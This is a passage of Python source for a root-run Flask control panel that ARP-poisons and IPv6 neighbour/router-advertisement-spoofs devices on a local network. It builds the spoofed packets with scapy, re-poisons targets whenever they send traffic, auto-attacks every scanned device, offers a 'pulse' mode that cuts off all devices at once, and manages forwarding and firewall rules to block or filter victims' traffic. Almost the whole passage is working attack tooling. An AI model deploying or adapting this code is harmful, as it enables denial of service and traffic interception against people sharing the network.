                        continue
                    if self._is_blocked_mac(mac, family="ipv6") or mac in self.ipv6_by_mac:
                        self._record_ipv6(mac, addr)
                if pkt.haslayer(ICMPv6ND_NA):
                    try:
                        self._record_ipv6(mac, pkt[ICMPv6ND_NA].tgt)
                    except Exception:
                        pass
        for ip, mac in seen:
            with self.lock:
                self.known_macs[ip] = mac
                old_ip = self._seen_snapshot.get(mac)
                if old_ip and old_ip != ip:
                    self._add_event(
                        "ip_change", f"{mac} changed IP {old_ip} -> {ip}", ip=ip, mac=mac
                    )
                elif not old_ip:
                    self._add_event(
                        "new_device", f"Passively discovered {ip} ({mac})", ip=ip, mac=mac
                    )
                self._seen_snapshot[mac] = ip

    def _get_or_build_poison(self, ip, mac, mode):
        key = (ip, mac.lower(), mode)
        with self.lock:
            cached = self._poison_cache.get(key)
        if cached:
            return cached
        real_mac = self.real_mac
        use_v4 = self._mode_allows(mode, "ipv4")
        use_v6 = self._mode_allows(mode, "ipv6")
        v4_packets = []
        if use_v4:
            v4_packets = [
                Ether(dst=mac, src=real_mac)/ARP(
                    op=2, pdst=ip, hwdst=mac, psrc=self.gateway_ip, hwsrc=real_mac
                ),
                Ether(dst=self.gateway_mac, src=real_mac)/ARP(
                    op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=ip, hwsrc=real_mac
                ),
            ]
        v6_packets = []
        if use_v6:
            if self.gateway_ipv6:
                v6_packets.append(
                    Ether(dst=mac, src=real_mac)/IPv6(src=self.gateway_ipv6, dst="ff02::1")/
                    ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=1, O=1)/
                    ICMPv6NDOptDstLLAddr(lladdr=real_mac)
                )
                v6_packets.append(
                    Ether(dst=mac, src=real_mac)/IPv6(src=self.gateway_ipv6, dst="ff02::1")/
                    ICMPv6ND_RA(chlim=255, M=0, O=0, routerlifetime=0, prf='High')/
                    ICMPv6NDOptSrcLLAddr(lladdr=real_mac)
                )
            if self.local_ipv6_ll:
                v6_packets.append(
                    Ether(dst=mac, src=real_mac)/IPv6(src=self.local_ipv6_ll, dst="ff02::1")/
                    ICMPv6ND_RA(chlim=255, M=0, O=0, routerlifetime=1800, prf='High')/
                    ICMPv6NDOptSrcLLAddr(lladdr=real_mac)
                )
        with self.lock:
            if len(self._poison_cache) > 128:
                self._poison_cache.clear()
            self._poison_cache[key] = (v4_packets, v6_packets)
        return v4_packets, v6_packets

    def _force_repoison(self, ip, interval=0.06, burst=2):
        if not ip:
            return
        with self.lock:
            info = self.active_targets.get(ip)
            if not info or not info.get("running"):
                return
            mac = info.get("mac")
            mode = info.get("mode", "both")
            now = time.time()
            if now - self._last_repoison.get(ip, 0) < interval:
                return
            self._last_repoison[ip] = now
            if len(self._last_repoison) > 1024:
                cutoff = now - 30
                self._last_repoison = {
                    k: v for k, v in self._last_repoison.items() if v > cutoff
                }
        try:
            v4_packets, v6_packets = self._get_or_build_poison(ip, mac, mode)
            for pkt in v4_packets:
                sendp(pkt, count=burst, inter=0.004, verbose=False)
            for pkt in v6_packets:
                sendp(pkt, count=burst, inter=0.004, verbose=False)
        except Exception:
            pass

    def _force_repoison_by_mac(self, mac, interval=0.06):
        if not mac:
            return
        mac = mac.lower()
        with self.lock:
            ips = [
                ip for ip, info in self.active_targets.items()
                if str(info.get("mac", "")).lower() == mac and info.get("running")
            ]
        for ip in ips:
            self._force_repoison(ip, interval=interval)

    def _force_repoison_all(self, interval=0.06):
        with self.lock:
            ips = [
                ip for ip, info in self.active_targets.items()
                if info.get("running")
            ]
        for ip in ips:
            self._force_repoison(ip, interval=interval)

    def _handle_repoison(self, pkt):
        if not pkt.haslayer(Ether):
            return
        src_mac = str(pkt[Ether].src).lower()
        if src_mac == (self.real_mac or "").lower():
            return
        if pkt.haslayer(IP):
            for addr in (pkt[IP].src, pkt[IP].dst):
                if self._is_blocked_ip(addr):
                    self._force_repoison(addr, interval=0.12)
                    break
        elif pkt.haslayer(IPv6):
            for mac in (str(pkt[Ether].src).lower(), str(pkt[Ether].dst).lower()):
                if self._is_blocked_mac(mac, family="ipv6"):
                    self._force_repoison_by_mac(mac, interval=0.12)
                    break

    def _sync_firewall(self):
        with self.lock:
            targets = []
            for ip, info in self.active_targets.items():
                if not info.get("running"):
                    continue
                targets.append({
                    "ip": ip,
                    "mac": info.get("mac"),
                    "mode": info.get("mode", "both"),
                    "profile": info.get("profile", "all"),
                    "ports": list(info.get("ports") or []),
                    "allow_ports": list(info.get("allow_ports") or []),
                    "allow_ips": list(info.get("allow_ips") or []),
                    "ipv6_addrs": list(
                        info.get("ipv6_addrs")
                        or self.ipv6_by_mac.get(str(info.get("mac", "")).lower(), [])
                    ),
                })
        self.firewall.set_networks(
            gateway_ip=self.gateway_ip,
            gateway_ipv6=self.gateway_ipv6,
            local_nets4=self.local_nets4,
            local_nets6=self.local_nets6,
        )
        ok = self.firewall.sync(targets)
        self._update_forwarding_state(firewall_ok=ok)
        return ok

    def _update_forwarding_state(self, firewall_ok=None):
        if firewall_ok is None:
            firewall_ok = bool(self.firewall.available)
        with self.lock:
            running = [
                info for info in self.active_targets.values() if info.get("running")
            ]
            needs_forward = firewall_ok and any(
                info.get("profile", "all") in ("dns", "ports", "allowlist")
                for info in running
            )
        if needs_forward:
            self._toggle_ip_forwarding(enable=True)
        elif running:
            self._toggle_ip_forwarding(enable=False)
        else:
            self._restore_forwarding()

    @staticmethod
    def _normalize_options(profile=None, ports=None, allow_ports=None, allow_ips=None):
        return {
            "profile": profile if profile in PROFILES else "all",
            "ports": valid_ports(ports),
            "allow_ports": valid_ports(allow_ports),
            "allow_ips": valid_nets(allow_ips),
        }

    def _ensure_attack(self, ip, mac, mode=None, profile=None, ports=None,
                       allow_ports=None, allow_ips=None):
        if not ip or not mac or ip in (self.gateway_ip, self.local_ip):
            return False
        changed = False
        with self.lock:
            mode = mode if mode in ("ipv4", "ipv6", "both") else self.block_mode
            if profile is None:
                profile = self.block_profile
            opts = self._normalize_options(
                profile,
                self.block_ports if ports is None else ports,
                self.block_allow_ports if allow_ports is None else allow_ports,
                self.block_allow_ips if allow_ips is None else allow_ips,
            )
            self.known_macs[ip] = mac
            info = self.active_targets.get(ip)
            same = (
                info is not None
                and info.get("running")
                and str(info.get("mac", "")).lower() == mac.lower()
                and info.get("mode", "both") == mode
                and info.get("profile", "all") == opts["profile"]
                and list(info.get("ports") or []) == opts["ports"]
                and list(info.get("allow_ports") or []) == opts["allow_ports"]
                and list(info.get("allow_ips") or []) == opts["allow_ips"]
            )
            if same:
                thread = info.get("thread")
                if thread is not None and thread.is_alive():
                    return False
                thread = threading.Thread(target=self._spoof_loop, args=(ip, mac, mode), daemon=True)
                info["thread"] = thread
                info["running"] = True
                thread.start()
                return False
            if info is not None:
                info["running"] = False
            new_info = {
                "mac": mac,
                "running": True,
                "mode": mode,
                "profile": opts["profile"],
                "ports": opts["ports"],
                "allow_ports": opts["allow_ports"],
                "allow_ips": opts["allow_ips"],
                "ipv6_addrs": list(self.ipv6_by_mac.get(mac.lower(), [])),
                "since": time.time(),
                "thread": None,
            }
            self.active_targets[ip] = new_info
            thread = threading.Thread(target=self._spoof_loop, args=(ip, mac, mode), daemon=True)
            new_info["thread"] = thread
            changed = info is None
            thread.start()
        self._update_forwarding_state()
        self._sync_firewall()
        if changed:
            self._add_event("block", f"Blocking {ip} ({mac}) [{opts['profile']}]", ip=ip, mac=mac)
        return changed

    def toggle_attack(self, ip, mac, state, mode=None, profile=None, ports=None,
                      allow_ports=None, allow_ips=None):
        if state:
            self._ensure_attack(ip, mac, mode, profile, ports, allow_ports, allow_ips)
            with self.lock:
                self.blocklist.add(str(mac).lower())
                save_blocklist(self.blocklist)
        else:
            with self.lock:
                info = self.active_targets.pop(ip, None)
                if info:
                    info["running"] = False
                    mac = mac or info.get("mac")
                if mac:
                    self.blocklist.discard(str(mac).lower())
                    save_blocklist(self.blocklist)
            if mac:
                self._restore(ip, mac)
            self._update_forwarding_state()
            self._sync_firewall()
            self._add_event("unblock", f"Restored {ip} ({mac})", ip=ip, mac=mac)

    def toggle_all(self, state, devices=None, mode=None, profile=None, ports=None,
                   allow_ports=None, allow_ips=None):
        with self.lock:
            if mode in ("ipv4", "ipv6", "both"):
                self.block_mode = mode
            if profile in PROFILES:
                self.block_profile = profile
            if ports is not None:
                self.block_ports = valid_ports(ports)
            if allow_ports is not None:
                self.block_allow_ports = valid_ports(allow_ports)
            if allow_ips is not None:
                self.block_allow_ips = valid_nets(allow_ips)
            self.global_state = state
            use_mode = self.block_mode
            use_profile = self.block_profile
            use_ports = list(self.block_ports)
            use_allow_ports = list(self.block_allow_ports)
            use_allow_ips = list(self.block_allow_ips)
        if state:
            if not devices:
                devices = self.scan()
            for dev in devices:
                ip, mac = dev.get("ip"), dev.get("mac")
                if ip and mac and ip not in (self.gateway_ip, self.local_ip):
                    self._ensure_attack(
                        ip, mac, use_mode, use_profile,
                        use_ports, use_allow_ports, use_allow_ips,
                    )
                    with self.lock:
                        self.blocklist.add(str(mac).lower())
            with self.lock:
                save_blocklist(self.blocklist)
        else:
            with self.lock:
                targets = [(ip, info.get("mac")) for ip, info in self.active_targets.items()]
                for info in self.active_targets.values():
                    info["running"] = False
                self.active_targets.clear()
                self.blocklist.clear()
                save_blocklist(self.blocklist)
            for ip, mac in targets:
                if mac:
                    self._restore(ip, mac)
            self._update_forwarding_state()
            self._sync_firewall()

    def _restore(self, ip, mac):
        if not mac:
            return
        if self.gateway_mac and self.gateway_ip:
            try:
                pkt_target = Ether(dst=mac, src=self.gateway_mac)/ARP(
                    op=2, pdst=ip, hwdst=mac, psrc=self.gateway_ip, hwsrc=self.gateway_mac
                )
                pkt_gateway = Ether(dst=self.gateway_mac, src=mac)/ARP(
                    op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=ip, hwsrc=mac
                )
                sendp(pkt_target, count=7, inter=0.01, verbose=False)
                sendp(pkt_gateway, count=7, inter=0.01, verbose=False)
            except Exception:
                pass
        with self.lock:
            peers = [
                (pip, pmac) for pip, pmac in self.known_macs.items()
                if pip not in (ip, self.gateway_ip, self.local_ip)
                and pmac and pmac.lower() != mac.lower()
            ]
        for pip, pmac in peers:
            try:
                sendp(Ether(dst=mac, src=pmac)/ARP(
                    op=2, pdst=ip, hwdst=mac, psrc=pip, hwsrc=pmac
                ), count=2, verbose=False)
                sendp(Ether(dst=pmac, src=mac)/ARP(
                    op=2, pdst=pip, hwdst=pmac, psrc=ip, hwsrc=mac
                ), count=2, verbose=False)
            except Exception:
                pass
        if self.gateway_ipv6 and self.gateway_mac:
            try:
                na = Ether(dst=mac, src=self.gateway_mac)/\
                     IPv6(src=self.gateway_ipv6, dst="ff02::1")/\
                     ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=1, O=1)/\
                     ICMPv6NDOptDstLLAddr(lladdr=self.gateway_mac)
                ra = Ether(dst=mac, src=self.gateway_mac)/\
                     IPv6(src=self.gateway_ipv6, dst="ff02::1")/\
                     ICMPv6ND_RA(chlim=255, M=0, O=0, routerlifetime=1800)/\
                     ICMPv6NDOptSrcLLAddr(lladdr=self.gateway_mac)
                sendp(na, count=3, inter=0.01, verbose=False)
                sendp(ra, count=3, inter=0.01, verbose=False)
            except Exception:
                pass

    def stop_all(self, clear_blocklist=True):
        with self.lock:
            self.global_state = False
            self.periodic_interval = None
            targets = [(ip, info.get("mac")) for ip, info in self.active_targets.items()]
            for info in self.active_targets.values():
                info["running"] = False
            self.active_targets.clear()
            if clear_blocklist:
                self.blocklist.clear()
                save_blocklist(self.blocklist)
        for ip, mac in targets:
            if mac:
                self._restore(ip, mac)
        self._restore_forwarding()
        self._sync_firewall()

    def shutdown(self):
        self.is_running = False
        self.stop_all()
        self.firewall.clear()
        try:
            if self.sniffer is not None:
                self.sniffer.stop()
        except Exception:
            pass

    def _reconcile_targets(self, devices):
        with self.lock:
            global_block = self.global_state
            default_mode = self.block_mode
            default_profile = self.block_profile
            default_ports = list(self.block_ports)
            default_allow_ports = list(self.block_allow_ports)
            default_allow_ips = list(self.block_allow_ips)
            active_by_mac = {}
            for info in self.active_targets.values():
                if info.get("running"):
                    active_by_mac[str(info.get("mac", "")).lower()] = {
                        "mode": info.get("mode", default_mode),
                        "profile": info.get("profile", default_profile),
                        "ports": list(info.get("ports") or []),
                        "allow_ports": list(info.get("allow_ports") or []),
                        "allow_ips": list(info.get("allow_ips") or []),
                    }
            blocklist = set(self.blocklist)
        by_mac = {dev.get("mac", "").lower(): dev for dev in devices if dev.get("mac")}
        for dev in devices:
            ip, mac = dev.get("ip"), dev.get("mac")
            if not ip or not mac or ip in (self.gateway_ip, self.local_ip):
                continue
            mac_l = mac.lower()
            if global_block:
                self._ensure_attack(
                    ip, mac, default_mode, default_profile,
                    default_ports, default_allow_ports, default_allow_ips,
                )
            elif mac_l in active_by_mac or mac_l in blocklist:
                opts = active_by_mac.get(mac_l) or {
                    "mode": default_mode,
                    "profile": default_profile,
                    "ports": default_ports,
                    "allow_ports": default_allow_ports,
                    "allow_ips": default_allow_ips,
                }
                self._ensure_attack(
                    ip, mac, opts["mode"], opts["profile"],
                    opts["ports"], opts["allow_ports"], opts["allow_ips"],
                )

        with self.lock:
            tracked = [
                (ip, info.get("mac"), info.get("mode", default_mode),
                 info.get("profile", default_profile), info.get("ports"),
                 info.get("allow_ports"), info.get("allow_ips"))
                for ip, info in self.active_targets.items()
            ]
        for old_ip, mac, mode, profile, ports, allow_ports, allow_ips in tracked:
            if not mac:
                continue
            dev = by_mac.get(mac.lower())
            if dev and dev.get("ip") and dev["ip"] != old_ip:
                with self.lock:
                    info = self.active_targets.pop(old_ip, None)
                    if info:
                        info["running"] = False
                self._restore(old_ip, mac)
                self._ensure_attack(
                    dev["ip"], mac, mode, profile, ports, allow_ports, allow_ips
                )
                self._update_forwarding_state()
                self._sync_firewall()

    def _periodic_scan_loop(self, interval):
        while self.is_running and self.periodic_interval is not None:
            time.sleep(interval)
            if not self.is_running or self.periodic_interval is None:
                break
            try:
                devices = self.scan()
                self._reconcile_targets(devices)
            except Exception:
                pass

    def start_periodic_scan(self, interval):
        """Start periodic network scanning at given interval (seconds)"""
        if self.periodic_thread is not None and self.periodic_thread.is_alive():
            return False, "Periodic scan already running"
        self.periodic_interval = interval
        self.periodic_thread = threading.Thread(target=self._periodic_scan_loop, args=(interval,), daemon=True)
        self.periodic_thread.start()
        return True, f"Periodic scan started: every {interval} seconds"

    def stop_periodic_scan(self):
        """Stop periodic scan and restore all targets"""
        self.periodic_interval = None
        if self.periodic_thread is not None:
            self.periodic_thread = None
        self.toggle_all(False, None)
        return True, "Periodic scan stopped, all targets restored"

    def set_pulse_duration(self, seconds):
        """Set pulse mode duration in seconds"""
        self.pulse_duration = seconds
        self.pulse_timer = None
        return True, f"Pulse mode set: {seconds} seconds"

    def pulse_attack(self):
        """Start pulse mode - cut all devices, auto-restore after duration"""
        if self.pulse_duration is None:
            return False, "Pulse duration not set. Use set_pulse_duration() first"
        with self.lock:
            self._pulse_token += 1
            token = self._pulse_token
        duration = self.pulse_duration
        self.toggle_all(True, None)

        def restore_after_pulse():
            time.sleep(duration)
            with self.lock:
                if token != self._pulse_token:
                    return
            self.toggle_all(False, None)
            self.pulse_duration = None
            self.pulse_timer = None

        self.pulse_timer = threading.Thread(target=restore_after_pulse, daemon=True)
        self.pulse_timer.start()
        return True, f"Pulse mode active: will restore in {duration} seconds"

    def scan_and_attack(self):
        """Scan network and auto-attack any new devices not already being tracked"""
        devices = self.scan()
        newly_attacked = 0
        for dev in devices:
            ip, mac = dev.get("ip"), dev.get("mac")
            if not ip or not mac or ip in (self.gateway_ip, self.local_ip):
                continue
            with self.lock:
                info = self.active_targets.get(ip)
                default_mode = self.block_mode
                default_profile = self.block_profile
                default_ports = list(self.block_ports)
                default_allow_ports = list(self.block_allow_ports)
                default_allow_ips = list(self.block_allow_ips)
            if info is None:
                self._ensure_attack(
                    ip, mac, default_mode, default_profile,
                    default_ports, default_allow_ports, default_allow_ips,
                )
                with self.lock:
                    self.blocklist.add(mac.lower())
                    save_blocklist(self.blocklist)
                newly_attacked += 1
            elif str(info.get("mac", "")).lower() != mac.lower():
                mode = info.get("mode", default_mode)
                profile = info.get("profile", default_profile)
                ports = info.get("ports", default_ports)
                allow_ports = info.get("allow_ports", default_allow_ports)
                allow_ips = info.get("allow_ips", default_allow_ips)
                with self.lock:
                    self.active_targets.pop(ip, None)
                    info["running"] = False
                self._restore(ip, info.get("mac"))
                self._ensure_attack(
                    ip, mac, mode, profile, ports, allow_ports, allow_ips
                )
                newly_attacked += 1
            else:
                self._ensure_attack(
                    ip, mac, info.get("mode", default_mode),
                    info.get("profile", default_profile),
                    info.get("ports", default_ports),
                    info.get("allow_ports", default_allow_ports),
                    info.get("allow_ips", default_allow_ips),
                )
        self._reconcile_targets(devices)
        return True, f"Scanned {len(devices)} devices, attacked {newly_attacked} new ones"

    def panic_restore(self):
        with self.lock:
            self._pulse_token += 1
            self.pulse_duration = None
        self.stop_all()
        self.firewall.clear()
        return True, "Panic restore complete: all targets restored and firewall cleared"


manager = ArpManager()
auth_manager = AuthManager(app, logger=print)


def _client_ip():
    return request.remote_addr or "unknown"


def _json_body():
    data = request.get_json(silent=True)
    return data if isinstance(data, dict) else None


def _bad(message, code=400):
    return jsonify({"status": "error", "message": message}), code


def _valid_ip(value):
    try:
        return str(ipaddress.ip_address(str(value)))
    except ValueError:
        return None


def _parse_port_list(value, field):
    if value is None:
        return None, None
    if isinstance(value, str):
        parts = [p.strip() for p in value.split(",") if p.strip()]
    elif isinstance(value, list):
        parts = value
    else:
        return None, f"{field} must be a list of ports"
    out = []
    for part in parts:
        try:
            port = int(part)
        except (TypeError, ValueError):
            return None, f"{field} contains an invalid port"
        if not 1 <= port <= 65535:
            return None, f"{field} port out of range: {port}"
        out.append(port)
    return sorted(set(out)), None


def _parse_net_list(value, field):
    if value is None:
        return None, None
    if isinstance(value, str):
        parts = [p.strip() for p in value.split(",") if p.strip()]
    elif isinstance(value, list):
        parts = value
    else:
        return None, f"{field} must be a list of IPs or CIDRs"
    out = []
    for part in parts:
        try:
            net = ipaddress.ip_network(str(part).strip(), strict=False)
        except ValueError:
            return None, f"{field} contains an invalid IP/CIDR: {part}"
        if str(net) not in out:
            out.append(str(net))
    return out, None


@app.before_request
def _auth_guard():
    path = request.path
    if path == "/health" or path.startswith("/static/"):
        return None
    if path == "/login":
        if request.method == "POST":
            token = request.form.get("csrf_token") or request.headers.get("X-CSRF-Token")
            if not csrf_ok(token):
                return render_template(
                    "login.html", csrf_token=csrf_token(),
                    error="Session expired. Please try again.",
                ), 403
        return None
    if not session.get("auth"):
        if path.startswith("/api/"):
            return jsonify({"status": "error", "message": "Authentication required"}), 401
        return redirect(url_for("login"))
    if request.method in ("POST", "PUT", "PATCH", "DELETE"):
        token = request.headers.get("X-CSRF-Token")
        if not token:
            data = request.get_json(silent=True)
            if isinstance(data, dict):
                token = data.get("csrf_token")
        if not csrf_ok(token):
            return jsonify({"status": "error", "message": "Invalid or missing CSRF token"}), 403
    return None


@app.route("/health")
def health():
    return jsonify({"status": "ok"})


@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "GET":
        if session.get("auth"):
            return redirect(url_for("index"))
        return render_template("login.html", csrf_token=csrf_token())
    client_ip = _client_ip()
    if not auth_manager.login_allowed(client_ip):
        audit("login_blocked", client_ip)
        return render_template(
            "login.html", csrf_token=csrf_token(),
            error="Too many attempts. Wait a few minutes and try again.",
        ), 429
    password = request.form.get("password", "")
    if auth_manager.verify(password):
        auth_manager.reset_attempts(client_ip)
        session.clear()
        session.permanent = True
        session["auth"] = True
        csrf_token()
        audit("login_success", client_ip)
        return redirect(url_for("index"))
    auth_manager.record_failure(client_ip)
    audit("login_failure", client_ip)
    return render_template(
        "login.html", csrf_token=csrf_token(), error="Incorrect password.",
    ), 401


@app.route("/logout", methods=["POST"])
def logout():
    audit("logout", _client_ip())
    session.clear()
    return jsonify({"status": "success"})


@app.route("/api/change_password", methods=["POST"])
def change_password():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    current_password = data.get("current_password")
    new_password = data.get("new_password")
    if not isinstance(current_password, str) or not isinstance(new_password, str):
        return _bad("current_password and new_password are required")
    client_ip = _client_ip()
    limit_key = "password-change:" + client_ip
    if not auth_manager.login_allowed(limit_key):
        audit("password_change_blocked", client_ip)
        return _bad("Too many attempts. Wait a few minutes and try again.", 429)
    ok, message, reason = auth_manager.change_password(current_password, new_password)
    if not ok:
        if reason == "current":
            auth_manager.record_failure(limit_key)
            audit("password_change_failed", client_ip, reason="current_password")
        elif reason == "save":
            audit("password_change_failed", client_ip, reason="save_error")
        else:
            audit("password_change_failed", client_ip, reason="invalid_new_password")
        status = 400
        return _bad(message, status)
    auth_manager.reset_attempts(limit_key)
    audit("password_changed", client_ip)
    return jsonify({"status": "success", "message": message})


@app.route("/")
def index():
    return render_template("index.html", csrf_token=csrf_token())


@app.route("/api/scan")
def api_scan():
    try:
        devices = manager.scan()
        return jsonify({
            "status": "success", "devices": devices,
            "gateway": manager.gateway_ip, "mode": manager.block_mode,
            "profile": manager.block_profile,
        })
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)}), 500


@app.route("/api/mode", methods=["POST"])
def set_mode():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    mode = data.get("mode")
    if mode not in ("ipv4", "ipv6", "both"):
        return _bad("mode must be ipv4, ipv6 or both")
    success, message = manager.set_block_mode(mode)
    audit("set_mode", _client_ip(), mode=mode, success=success)
    status = 200 if success else 400
    return jsonify({"status": "success" if success else "error", "message": message}), status


@app.route("/api/profile", methods=["POST"])
def set_profile():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    profile = data.get("profile")
    if profile not in PROFILES:
        return _bad(f"profile must be one of: {', '.join(PROFILES)}")
    ports, error = _parse_port_list(data.get("ports"), "ports")
    if error:
        return _bad(error)
    allow_ports, error = _parse_port_list(data.get("allow_ports"), "allow_ports")
    if error:
        return _bad(error)
    allow_ips, error = _parse_net_list(data.get("allow_ips"), "allow_ips")
    if error:
        return _bad(error)
    if profile == "ports" and not valid_ports(
        ports if ports is not None else manager.block_ports
    ):
        return _bad("ports profile requires at least one port")
    success, message = manager.set_block_profile(profile, ports, allow_ports, allow_ips)
    audit(
        "set_profile", _client_ip(), profile=profile, ports=ports,
        allow_ports=allow_ports, allow_ips=allow_ips, success=success,
    )
    status = 200 if success else 400
    return jsonify({"status": "success" if success else "error", "message": message}), status


@app.route("/api/set_periodic", methods=["POST"])
def set_periodic():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    try:
        interval = int(data.get("interval", 0))
    except (TypeError, ValueError):
        return _bad("interval must be an integer")
    if not 1 <= interval <= 86400:
        return _bad("interval must be between 1 and 86400 seconds")
    success, message = manager.start_periodic_scan(interval)
    audit("set_periodic", _client_ip(), interval=interval, success=success)
    status = 200 if success else 400
    return jsonify({"status": "success" if success else "error", "message": message}), status


@app.route("/api/stop_periodic", methods=["POST"])
def stop_periodic_scan_api():
    success, message = manager.stop_periodic_scan()
    audit("stop_periodic", _client_ip(), success=success)
    return jsonify({"status": "success" if success else "error", "message": message})


@app.route("/api/set_pulse", methods=["POST"])
def set_pulse():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    try:
        seconds = int(data.get("duration", 0))
    except (TypeError, ValueError):
        return _bad("duration must be an integer")
    if not 1 <= seconds <= 86400:
        return _bad("duration must be between 1 and 86400 seconds")
    success, message = manager.set_pulse_duration(seconds)
    audit("set_pulse", _client_ip(), duration=seconds, success=success)
    status = 200 if success else 400
    return jsonify({"status": "success" if success else "error", "message": message}), status


@app.route("/api/pulse", methods=["POST"])
def pulse_attack_api():
    success, message = manager.pulse_attack()
    audit("pulse", _client_ip(), success=success)
    status = 200 if success else 400
    return jsonify({"status": "success" if success else "error", "message": message}), status


@app.route("/api/scan_and_attack", methods=["POST"])
def scan_and_attack_api():
    success, message = manager.scan_and_attack()
    audit("scan_and_attack", _client_ip(), success=success)
    return jsonify({"status": "success" if success else "error", "message": message})


@app.route("/api/panic", methods=["POST"])
def api_panic():
    success, message = manager.panic_restore()
    audit("panic_restore", _client_ip(), success=success)
    return jsonify({"status": "success" if success else "error", "message": message})


@app.route("/api/events")
def api_events():
    try:
        since = int(request.args.get("since", 0))
    except (TypeError, ValueError):
        since = 0
    with manager.lock:
        events = [ev for ev in manager.events if ev.get("seq", 0) > since]
        seq = manager._event_seq
    return jsonify({"status": "success", "events": events, "seq": seq})


@app.route("/api/toggle", methods=["POST"])
def api_toggle():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    ip = _valid_ip(data.get("ip"))
    mac = str(data.get("mac", "")).lower()
    if not ip:
        return _bad("Invalid IP address")
    if not valid_mac(mac):
        return _bad("Invalid MAC address")
    if not isinstance(data.get("state"), bool):
        return _bad("state must be true or false")
    mode = data.get("mode")
    if mode is not None and mode not in ("ipv4", "ipv6", "both"):
        return _bad("mode must be ipv4, ipv6 or both")
    profile = data.get("profile")
    if profile is not None and profile not in PROFILES:
        return _bad(f"profile must be one of: {', '.join(PROFILES)}")
    ports, error = _parse_port_list(data.get("ports"), "ports")
    if error:
        return _bad(error)
    allow_ports, error = _parse_port_list(data.get("allow_ports"), "allow_ports")
    if error:
        return _bad(error)
    allow_ips, error = _parse_net_list(data.get("allow_ips"), "allow_ips")
    if error:
        return _bad(error)
    effective_profile = profile or manager.block_profile
    if data.get("state") and effective_profile == "ports":
        effective_ports = ports if ports is not None else manager.block_ports
        if not valid_ports(effective_ports):
            return _bad("ports profile requires at least one port")
    manager.toggle_attack(
        ip, mac, data["state"], mode, profile, ports, allow_ports, allow_ips
    )
    audit(
        "toggle", _client_ip(), ip=ip, mac=mac, state=data["state"],
        mode=mode, profile=profile,
    )
    return jsonify({"status": "success"})


@app.route("/api/toggle_all", methods=["POST"])
def api_toggle_all():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    if not isinstance(data.get("state"), bool):
        return _bad("state must be true or false")
    mode = data.get("mode")
    if mode is not None and mode not in ("ipv4", "ipv6", "both"):
        return _bad("mode must be ipv4, ipv6 or both")
    profile = data.get("profile")
    if profile is not None and profile not in PROFILES:
        return _bad(f"profile must be one of: {', '.join(PROFILES)}")
    ports, error = _parse_port_list(data.get("ports"), "ports")
    if error:
        return _bad(error)
    allow_ports, error = _parse_port_list(data.get("allow_ports"), "allow_ports")
    if error:
        return _bad(error)
    allow_ips, error = _parse_net_list(data.get("allow_ips"), "allow_ips")
    if error:
        return _bad(error)
    devices = data.get("devices")
    if devices is not None:
        if not isinstance(devices, list):
            return _bad("devices must be a list")
        cleaned = []
        for dev in devices:
            if not isinstance(dev, dict):
                return _bad("Each device must be an object")
            ip = _valid_ip(dev.get("ip"))
            mac = str(dev.get("mac", "")).lower()
            if not ip or not valid_mac(mac):
                return _bad("Invalid device ip or mac in devices")
            cleaned.append({"ip": ip, "mac": mac})
        devices = cleaned
    if data["state"]:
        effective_profile = profile or manager.block_profile
        effective_ports = ports if ports is not None else manager.block_ports
        if effective_profile == "ports" and not valid_ports(effective_ports):
            return _bad("ports profile requires at least one port")
    manager.toggle_all(
        data["state"], devices, mode, profile, ports, allow_ports, allow_ips
    )
    audit(
        "toggle_all", _client_ip(), state=data["state"], mode=mode,
        profile=profile, count=len(devices) if devices else None,
    )
    return jsonify({"status": "success"})


@app.route("/api/nickname", methods=["POST"])
def set_nickname():
    data = _json_body()
    if data is None:
        return _bad("JSON body required")
    mac = str(data.get("mac", "")).lower()
    if not valid_mac(mac):
        return _bad("Invalid MAC address")
    name = data.get("name")
    icon = data.get("icon")
    if not isinstance(name, str) or not isinstance(icon, str):
        return _bad("name and icon must be strings")
    name = name.strip()
    icon = icon.strip()
    if not name or len(name) > 64 or any(ord(c) < 32 for c in name):
        return _bad("name must be 1-64 printable characters")
    if not re.fullmatch(r"[a-z0-9-]{1,32}", icon):
        return _bad("icon must match [a-z0-9-]")
    db = load_db()
    db.setdefault("devices", {})[mac] = {"name": name, "icon": icon}
    save_db(db)
    audit("nickname", _client_ip(), mac=mac, name=name, icon=icon)
    return jsonify({"status": "success"})


@app.route("/api/status")
def api_status():
    with manager.bw_lock:
        ips = list(manager.bandwidth_stats.keys())
    stats = {ip: manager.get_bandwidth(ip) for ip in ips}
    with manager.lock:
        blocked = list(manager.active_targets.keys())
        target_modes = {
            ip: info.get("mode", manager.block_mode)
            for ip, info in manager.active_targets.items()
        }
        target_profiles = {
            ip: info.get("profile", manager.block_profile)
            for ip, info in manager.active_targets.items()
        }
        target_ipv6 = {
            ip: list(info.get("ipv6_addrs") or [])
            for ip, info in manager.active_targets.items()
        }
        global_state = manager.global_state
        block_mode = manager.block_mode
        block_profile = manager.block_profile
        block_ports = list(manager.block_ports)
        block_allow_ports = list(manager.block_allow_ports)
        block_allow_ips = list(manager.block_allow_ips)
        blocklist = sorted(manager.blocklist)
        hostnames = dict(manager.hostname_by_ip)
        hostnames_by_mac = dict(manager.hostname_by_mac)
        events = list(manager.events)
        event_seq = manager._event_seq
    return jsonify({
        "status": "success", "bandwidth": stats,
        "blocked": blocked, "target_modes": target_modes,
        "target_profiles": target_profiles,
        "target_ipv6": target_ipv6,
        "global_state": global_state, "mode": block_mode,
        "profile": block_profile, "ports": block_ports,
        "allow_ports": block_allow_ports, "allow_ips": block_allow_ips,
        "blocklist": blocklist, "hostnames": hostnames,
        "hostnames_by_mac": hostnames_by_mac,
        "events": events, "event_seq": event_seq,
    })


if __name__ == "__main__":
    if os.getuid() != 0:
        print("[!] Must run as root (sudo)")
        sys.exit(1)

    def signal_handler(sig, frame):
        print("\nShutting down and restoring network...")
